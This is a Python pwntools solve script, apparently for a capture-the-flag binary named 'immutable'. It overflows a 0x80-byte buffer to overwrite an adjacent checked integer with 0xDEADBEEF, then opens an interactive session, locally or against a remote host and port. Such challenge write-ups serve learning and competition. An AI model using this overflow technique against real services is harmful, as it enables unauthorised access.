#!/usr/bin/env python3
# python3 solve.py              run against the local binary
# python3 solve.py HOST PORT    run against a remote service
from pwn import *
import sys

BIN = "./immutable"

context.binary = ELF(BIN, checksec=False)


def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(context.binary.path)


def main():
    io = conn()

    payload = b"A" * 0x80        # fill the buffer
    payload += p32(0xDEADBEEF)   # the checked integer comes right after it

    io.sendlineafter(b"Give me a input: ", payload)
    io.interactive()


if __name__ == "__main__":
    main()
